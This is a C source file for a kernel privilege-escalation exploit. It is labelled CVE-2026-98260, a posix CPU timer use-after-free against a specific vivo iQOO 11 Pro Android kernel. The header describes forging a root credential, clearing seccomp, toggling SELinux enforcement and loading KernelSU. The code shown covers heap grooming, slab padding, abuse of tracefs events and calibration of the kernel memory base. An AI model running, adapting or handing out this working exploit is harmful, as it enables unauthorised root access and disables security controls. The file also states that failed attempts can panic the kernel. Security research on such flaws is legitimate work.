/*
 * CVE-2026-98260 — posix CPU timer UAF to uid-0 KernelSU late-load
 * Target : vivo PD2254 (iQOO 11 Pro, V2254A), 5.15.197-gfdd366a15376-dirty
 * SELinux: Enforcing -> clean 1-byte permissive for the handoff, then back
 *          to Enforcing once the module is loaded
 *
 * Two invocations, same binary:
 *
 *   selwrite
 *     Diagnostic only: plant once and write selinux_state.enforcing = 0 with
 *     the 8-byte UAF store.  That store also clobbers the policycap bytes
 *     (+3..), which is why `root` no longer uses this path.
 *
 *   root / caps
 *     Trigger the UAF to point the child's task->cred at a forged cred image
 *     in the reclaimed k_itimer page, repair uid/euid, clear
 *     thread_info.flags and seccomp.mode, then wake the child.  The worker
 *     (uid 0, kernel SID, CAP_MAC_ADMIN) does a clean 1-byte setenforce(0),
 *     reloads the policy to repair policycap bytes an old selwrite left, and
 *     execs libksud.so late-load.  A fake-cred watchdog writes enforcing=1
 *     once /proc/modules shows kernelsu.  The parent holds the fake page.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel). Reboot
 * is the only cleanup. Event ids and the linear-map base are discovered at
 * runtime; tracefs metadata is not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/xattr.h>
#include <sys/mount.h>
#include <linux/io_uring.h>

/*
 * The trigger execs this same binary with argv[0] == "" and an empty
 * environment.  If that exec returns to userspace at all, begin_new_exec()
 * ran to completion and the normal path dequeued the timer node, so there is
 * no UAF to reclaim.  The constructor runs before main and drops a marker
 * the planting parent can check after the zombie appears.
 */
__attribute__((constructor)) static void trigger_exec_marker(void)
{
    char buf[64] = {0};
    int fd = open("/proc/self/cmdline", O_RDONLY);

    if (fd < 0)
        return;
    int n = (int)read(fd, buf, sizeof(buf) - 1);

    close(fd);
    if (n > 0 && buf[0] == 0)
    {
        int m = open("/data/local/tmp/98260_exec_ran",
                     O_WRONLY | O_CREAT | O_TRUNC, 0666);

        if (m >= 0)
            close(m);
    }
}

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
/* PD2254 layout: g_nfill long-lived timers before the victim, then the
 * victim, then PADS timers to fill the victim's slab (31 objects/slab).
 * The profile may override all three for another kernel's slab geometry. */
#define PADS 30
#define POST_COUNT 29
#define FILL_COUNT 2071
/* Optional tail after the victim; g_tail defaults to 0. */
#define VICTIM_IDX 2048
static int g_victim_idx = VICTIM_IDX;
static int g_nfill = FILL_COUNT;
/* 2071 + 30 = 2101, and 2101 % 31 == 24: the victim lands in the second
 * page of its slab.  On a split, the first order-0 request takes the slab's
 * first page and the node page is left for the next allocation. */
static int g_nfill_base = FILL_COUNT;
static int g_nfill_bias;
/* Tail after the victim.  Default 0: the victim must be the *last* timer
 * created so its slab empties last in exit_itimers()' idr walk.  The block
 * then hits the buddy list head with no later frees to bury it, which is
 * what lets the next allocation of that order take it. */
static int g_tail = 0;
/* Timers created right after the victim to fill its slab.  A full slab is
 * unfrozen by the allocator, so when exit_itimers() later empties it the
 * normal discard_slab() path runs instead of keeping it on the CPU partial
 * list (that is what happens when the victim is the only object). */
static int g_post = POST_COUNT;
static int g_pads = PADS;
static int g_plant_attempt;
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#ifndef MADV_DONTDUMP
#define MADV_DONTDUMP 16
#endif
#define SOCKBUF 8192

/* ------------------------------------------------------------------------- *
 * PD2254 (iQOO 11 Pro) / 5.15.197-gfdd366a15376-dirty
 * All target constants come from src/pd2254_offsets.h, extracted from
 * boot_b.img (b slot, 2026-10-28 partition dump).
 * ------------------------------------------------------------------------- */
#include "pd2254_offsets.h"

/* do_timer_create's bl kmem_cache_alloc return site (derived by disassembly). */
#define STATIC_TIMER_SITE   TIMER_ALLOC_SITE_VA
#define TIMER_SITE_LOW21    TIMER_ALLOC_LOW21
/* TIMER_ALLOC (0x108) comes from pd2254_offsets.h. */

/* cred_jar on this build: kmem trace bytes_req=0xb8, objsize=0xc0
 * (measured by the credsite diagnostic; BTF sizeof(cred) is 0xb0). */
#define CRED_REQ            0xb8ULL
#define CRED_ALLOC          0xc0ULL

/* 5.15 kernel link-time symbols and BTF offsets. */
#define SELINUX_STATE_STATIC PD2254_SYM_VA(OFF_SELINUX_ENFORCING)

/* task_struct / cred layout defaults for PD2254 5.15.197 (BTF); schema 2
 * profiles replace them at runtime. */
#define COPY_PROCESS_LOW21  TASK_ALLOC_LOW21
/* TASK_ALLOC_BYTES (0x1480) comes from pd2254_offsets.h. */
#define FULLCAP             0x1ffffffffffULL

/* Link-time symbols for the fake cred's refcounted sub-objects. */
#define INIT_USER_NS_STATIC PD2254_SYM_VA(OFF_INIT_USER_NS)
#define INIT_UCOUNTS_STATIC PD2254_SYM_VA(OFF_INIT_UCOUNTS)
#define INIT_GROUPS_STATIC  PD2254_SYM_VA(OFF_INIT_GROUPS)
#define SELINUX_BLOB_OFF    0x0ULL
#define SELINUX_SID_KERNEL  1U

/*
 * Build profile.  Everything defined above is the verified image for
 * PD2254_RELEASE.  Schema 1 profiles may override only the fields that
 * differ between 5.15.197 builds (selinux_state and init_* symbol offsets,
 * the two kmem call sites) and their struct layout must equal the constants
 * this binary was built with.  Schema 2 profiles carry the whole struct
 * layout (task/cred/k_itimer + sizes) and are used for kernels that do not
 * share the 5.15 GKI layout, e.g. BTF-less 5.10 builds.
 */
struct pd_profile
{
    unsigned long long kimage_text_base;
    unsigned long long selinux_state;
    unsigned long long init_user_ns;
    unsigned long long init_ucounts;
    unsigned long long init_groups;
    unsigned long long timer_alloc_site;
    unsigned long long task_alloc_site;
    unsigned int timer_low21;
    unsigned int task_low21;
    unsigned int task_bytes;
    unsigned int schema;
    unsigned int task_cred;
    unsigned int task_real_cred;
    unsigned int task_seccomp;
    unsigned int task_comm;
    unsigned int cred_size;
    unsigned int cred_uid;
    unsigned int cred_gid;
    unsigned int cred_suid;
    unsigned int cred_sgid;
    unsigned int cred_euid;
    unsigned int cred_egid;
    unsigned int cred_fsuid;
    unsigned int cred_fsgid;
    unsigned int cred_securebits;
    unsigned int cred_cap_inheritable;
    unsigned int cred_cap_permitted;
    unsigned int cred_cap_effective;
    unsigned int cred_cap_bset;
    unsigned int cred_cap_ambient;
    unsigned int cred_security;
    unsigned int cred_user;
    unsigned int cred_user_ns;
    unsigned int cred_ucounts;
    unsigned int cred_group_info;
    unsigned int kitimer_size;
    unsigned int kitimer_cpu_node;
    unsigned int has_ucounts;
    unsigned int cred_req;
    unsigned int cred_alloc;
    unsigned int pad_count;
    unsigned int post_count;
    unsigned int fill_count;
    int from_file;
};

/* Release reported by --release/logs: the compiled target until a profile
 * supplies the actual running kernel. */
static char g_release[128] = PD2254_RELEASE;

static struct pd_profile g_prof = {
    PD2254_KIMAGE_TEXT_BASE,
    SELINUX_STATE_STATIC,
    INIT_USER_NS_STATIC,
    INIT_UCOUNTS_STATIC,
    INIT_GROUPS_STATIC,
    TIMER_ALLOC_SITE_VA,
    0,
    TIMER_ALLOC_LOW21,
    TASK_ALLOC_LOW21,
    TASK_ALLOC_BYTES,
    1,
    TASK_CRED,
    TASK_REAL_CRED,
    TASK_SECCOMP,
    TASK_COMM,
    CRED_SIZE,
    CRED_UID,
    CRED_UID + 4,
    CRED_UID + 8,
    CRED_UID + 0xc,
    CRED_EUID,
    CRED_EUID + 4,
    CRED_EUID + 8,
    CRED_EUID + 0xc,
    CRED_UID + 0x20,
    CRED_CAP_INHERITABLE,
    CRED_CAP_PERMITTED,
    CRED_CAP_EFFECTIVE,
    CRED_CAP_BSET,
    CRED_CAP_AMBIENT,
    CRED_SECURITY,
    CRED_USER,
    CRED_USER_NS,
    CRED_UCOUNTS,
    CRED_GROUP_INFO,
    KITIMER_SIZE,
    KITIMER_IT_CPU_NODE,
    1,
    CRED_REQ,
    CRED_ALLOC,
    PADS,
    POST_COUNT,
    FILL_COUNT,
    0,
};

/* The 5.15.197 kernel has a single timer/task allocation path. */

/* vivo vr.ko tracepoint (see pd2254_offsets.h) */

#define CHILD_HELLO 0x52445931
/* Author / distribution notice embedded in the binary. */
#define TIMER_AUTHOR "酷安 @moecho"
#define TIMER_NOTICE "禁止分发 / 仅供自有或授权设备研究使用"

/* Fake-cred child -> parent report.  The child runs with the kernel SID, so
 * under Enforcing it cannot write /data/local/tmp/98260.log; the pipe is the
 * only channel that always reports what happened. */
struct child_report
{
    int se_rc;     /* setenforce(0) return value */
    int se_errno;  /* its errno */
    int worker;    /* fork() pid, or -errno when fork failed */
};

static _Atomic int g_go, g_locker_started, g_locker_cpu;
static _Atomic int g_mprotect_count;
/* /proc/<pid>/stack readers hold signal->exec_update_lock for read, which
 * turns exec_mmap()'s down_write_killable() into the killable slow path. */
static _Atomic int g_rd_run;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide;
static int g_held;
/* Once the fake cred lives in a reclaimed io_uring block, releasing the
 * spray pool returns that page to the buddy: cred_jar then reuses it for a
 * real cred and the child silently ends up with the shell's caps again. */
static int g_keep_ur;
static int g_caps;
static unsigned long long g_child_task;
static unsigned g_t_page_alloc, g_t_page_free;
/* Last mm_page_free record that covered node_pfn; logged to tell a real
 * slab discard (pfn == slab_pfn, order == 1) from a merged block or a
 * misaligned false positive. */
static unsigned long long g_free_pfn;
static unsigned g_free_order;
/* io_uring spray: one 8 KB order-1 block per ring and per SQE array. */
static int g_ur_tid;
static _Atomic int g_ps_tid[8];
static _Atomic int g_ps_run;
/* The RCU callback that discards the k_itimer slab runs on whichever CPU
 * the RCU core picks (measured: cpu2 once, cpu0 the next time), and an
 * order-1 PCP page can only be taken by an order-1 request on that same
 * CPU.  One parked worker per CPU, woken by the ring the free record was
 * found in, does the small-order burst locally. */
static _Atomic int g_cpu_burst[8];
static _Atomic int g_cpu_burst_done[8];
static _Atomic int g_main_tid;

static void logf(const char *fmt, ...);

static void slab_usage(const char *tag)
{
    static int enabled = -1;
    FILE *f;
    char line[256];

    if (enabled < 0)
        enabled = getenv("SLAB_DEBUG") != NULL;
    if (!enabled)
        return;
    f = fopen("/proc/slabinfo", "r");
    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    va_list ap;
    char buf[1024];

    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    fputs(buf, stdout);
    fflush(stdout);
    (void)fsync(STDOUT_FILENO);
    int fd = open("/data/local/tmp/98260.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd >= 0)
    {
        (void)write(fd, buf, strlen(buf));
        close(fd);
    }
}

static long meminfo_kb(const char *key)
{
    FILE *f = fopen("/proc/meminfo", "r");
    char line[256];
    long val = -1;
    size_t klen = strlen(key);

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        if (strncmp(line, key, klen) == 0 && line[klen] == ':')
        {
            val = strtol(line + klen + 1, NULL, 10);
            break;
        }
    }
    fclose(f);
    return val;
}

static void log_rlimit(const char *name, int resource)
{
    struct rlimit rl;

    if (getrlimit(resource, &rl) != 0)
    {
        logf("[env] %s getrlimit failed: %s\n", name, strerror(errno));
        return;
    }
    logf("[env] %s soft=%llu hard=%llu\n", name,
         (unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max);
}

static void log_text_file(const char *path, const char *tag)
{
    FILE *f = fopen(path, "r");
    char line[256];

    if (!f)
    {
        logf("[env] %s unreadable: %s\n", tag, strerror(errno));
        return;
    }
    if (!fgets(line, sizeof(line), f))
    {
        fclose(f);
        logf("[env] %s empty\n", tag);
        return;
    }
    fclose(f);
    line[strcspn(line, "\r\n")] = 0;
    logf("[env] %s=%s\n", tag, line);
}

static void log_env(void)
{
    struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
    int ret, saved;

    log_rlimit("MEMLOCK", RLIMIT_MEMLOCK);
    log_rlimit("CORE", RLIMIT_CORE);
    log_rlimit("NOFILE", RLIMIT_NOFILE);
    logf("[env] MemAvailable=%ldkB MemFree=%ldkB\n",
         meminfo_kb("MemAvailable"), meminfo_kb("MemFree"));
    log_text_file("/proc/sys/kernel/core_pattern", "core_pattern");
    log_text_file("/proc/sys/kernel/perf_event_paranoid",
                  "perf_event_paranoid");

    errno = 0;
    ret = setrlimit(RLIMIT_MEMLOCK, &rl);
    saved = errno;
    logf("[env] setrlimit(MEMLOCK,infinity) ret=%d errno=%d(%s)\n",
         ret, saved, strerror(saved));
    log_rlimit("MEMLOCK(after)", RLIMIT_MEMLOCK);
}

/*
 * Lightweight identity shell.  This is not a packer: it keeps the exploit
 * entry untouched and only adds an embedded author/notice layer.
 */
static void print_notice(void)
{
    logf("========================================\n");
    logf(" Timer · CVE-2026-98260\n");
    logf(" 作者: %s\n", TIMER_AUTHOR);
    logf(" %s\n", TIMER_NOTICE);
    logf("========================================\n");
}

/*
 * A failed plant keeps its target as a zombie whose timerqueue still points
 * at the freed k_itimer node.  SLUB overwrites node.rb_right (object+0x80)
 * with the freelist pointer, so that zombie must never be reaped before a
 * kernel helper clears the task's cached queue pointer.  Record the pair so
 * the post-root zclean module can sanitize it later.
 */
static void record_held(int pid, unsigned long long node)
{
    char b[64];
    int n = snprintf(b, sizeof(b), "%d %#llx\n", pid, node);
    int fd = open("/data/local/tmp/98260_held",
                  O_WRONLY | O_CREAT | O_APPEND, 0666);

    if (fd >= 0)
    {
        if (n > 0)
            (void)!write(fd, b, (size_t)n);
        close(fd);
    }
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };

    /* Default buffer is only 1410 KB on this device; 4096 timer allocations
     * plus page events overflow it and drop the victim's mm_page_free record,
     * which makes free_seen flap between 0 and 1. 16 MB per CPU is enough. */
    wr(TR "/buffer_size_kb", "16384\n");
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

/* kmem_cache_alloc fires for every slab allocation in the kernel; left on
 * during the multi-second discard wait it overwrites the victim's
 * mm_page_free record in the per-CPU ring.  It is only needed to capture V,
 * so switch it off as soon as the timer records have been read. */
static void kmem_alloc_event(int on)
{
    wr(TR "/events/kmem/rss_stat/trigger",
       on ? "enable_event:kmem:kmem_cache_alloc\n"
          : "disable_event:kmem:kmem_cache_alloc\n");
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    unsigned long long ksize = g_prof.kitimer_size;
    unsigned long long kalign = (ksize + 0x3f) & ~0x3fULL;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        {
            unsigned long long low = site & 0x1fffffULL;
            if (low != g_prof.timer_low21)
                continue;
        }
        ptr = u64(b, i + 8);
        /* kmem trace reports object_size; SLAB may store the aligned size. */
        if ((u64(b, i + 16) != ksize && u64(b, i + 16) != kalign) ||
            (u64(b, i + 24) != ksize && u64(b, i + 24) != kalign) ||
            !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

static unsigned long long g_cred_ptrs[8];
static int g_cred_recs;

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || u64(b, i + 8) != g_prof.cred_req ||
            u64(b, i + 16) != g_prof.cred_alloc)
            continue;
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        /* Keep the LAST match: exec allocates the credential more than once
         * (prepare_exec_creds and the bprm/commit paths), and only the final
         * one is the cred the child actually runs with. */
        *site_out = site;
        *ptr_out = ptr;
        if (found < 8)
            g_cred_ptrs[found] = ptr;
        found++;
    }
    g_cred_recs = found;
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        {
            unsigned long long low = site & 0x1fffffULL;
            if (low != g_prof.task_low21)
                continue;
        }
        ptr = u64(b, i + 8);
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        /* task_struct_cachep rounds 0x1440 to 0x1640 on this build. */
        if (req != g_prof.task_bytes && alloc != g_prof.task_bytes &&
            req != 0x1440 && alloc != 0x1440 &&
            req != 0x1640 && alloc != 0x1640)
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

/*
 * A slab discard frees the whole order-1 block whose base is slab_pfn.  A
 * page-level free of node_pfn alone (order 0, pfn = slab_pfn + 1) is NOT the
 * event we are waiting for; accepting it used to burn the whole window on a
 * page the slab still owned.  Require the freed block to contain the slab
 * block start, so merged higher-order frees still match but page-level noise
 * does not.
 */
static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long slab_pfn)
{
    /*
     * Walk the ring backwards: it can hold ~16 MB of older records ahead of
     * the discard we are waiting for, and the newest matching free is the
     * one that matters.  i is the position of the record's pfn field, so the
     * same offsets as a forward walk apply.
     */
    if (n < 24)
        return 0;
    for (size_t off = 16; off <= n - 8; off += 4)
    {
        size_t i = n - off;
        unsigned long long apfn;
        unsigned order;

        if ((u32(b, i - 8) & 0xffff) != g_t_page_free)
            continue;
        apfn = u64(b, i);
        order = u32(b, i + 8);
        if (order > 10)
            continue;
        if (slab_pfn < apfn || slab_pfn >= apfn + (1ULL << order))
            continue;
        g_free_pfn = apfn;
        g_free_order = order;
        return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    /* S60 left free_type uninitialized; stack garbage made page_free a bogus
     * event id and base calibration flaky. Zero the whole table. */
    memset(pairs, 0, sizeof(pairs));

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = best->alloc_type;
        g_t_page_free = best->free_type;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != 1 ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, NULL);

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)u32(raw, i + 8) != 1 ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        logf("[base] made=%d best=%#llx count=%llu\n", made, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

/* PAD: discard_slab() only runs when the slab becomes empty *and*
 * the node already has >= min_partial(5) partially-free slabs.  Create a
 * batch of long-lived timers and free exactly one object per slab (31
 * objects/slab on this kernel), leaving every slab partially used. */
static timer_t g_pad_timers[512];
static int g_pad_n;

static void pad_partial(void)
{
    struct sigevent ev;
    int freed = 0;

    if (g_pad_n)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < 512; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_pad_timers[i]))
            break;
        g_pad_n++;
    }
    for (int i = 0; i < g_pad_n; i += 31)
    {
        if (g_pad_timers[i])
        {
            timer_delete(g_pad_timers[i]);
            g_pad_timers[i] = 0;
            freed++;
        }
    }
    logf("[pad] timers=%d freed=%d partial_slabs~%d\n", g_pad_n, freed, freed);
}

/*
 * Same trick, but issued after the exec thread has allocated all of its
 * timers and is paused before the go.  The first pad runs before the fork,
 * so the child's 2000+ filler allocations refill the one free slot in every
 * pad slab and nr_partial collapses again.  A late pad cannot be refilled,
 * so discard_slab() has its >= min_partial partial slabs when the victim
 * slab empties.
 */
static timer_t g_pad2_timers[4096];
static int g_pad2_n;

static void pad_partial_late(void)
{
    struct sigevent ev;
    int base = g_pad2_n;
    int freed = 0;

    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < 496 && g_pad2_n < 4096; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_pad2_timers[g_pad2_n]))
            break;
        g_pad2_n++;
    }
    for (int i = base; i < g_pad2_n; i += 31)
    {
        timer_delete(g_pad2_timers[i]);
        g_pad2_timers[i] = 0;
        freed++;
    }
    logf("[pad2] +%d total=%d freed=%d partial_slabs~%d\n",
         g_pad2_n - base, g_pad2_n, freed, freed);
}

static void pad2_reset(void)
{
    int n = g_pad2_n;

    for (int i = 0; i < n; i++)
    {
        if (g_pad2_timers[i])
        {
            timer_delete(g_pad2_timers[i]);
            g_pad2_timers[i] = 0;
        }
    }
    g_pad2_n = 0;
    logf("[pad2] reset n=%d\n", n);
}

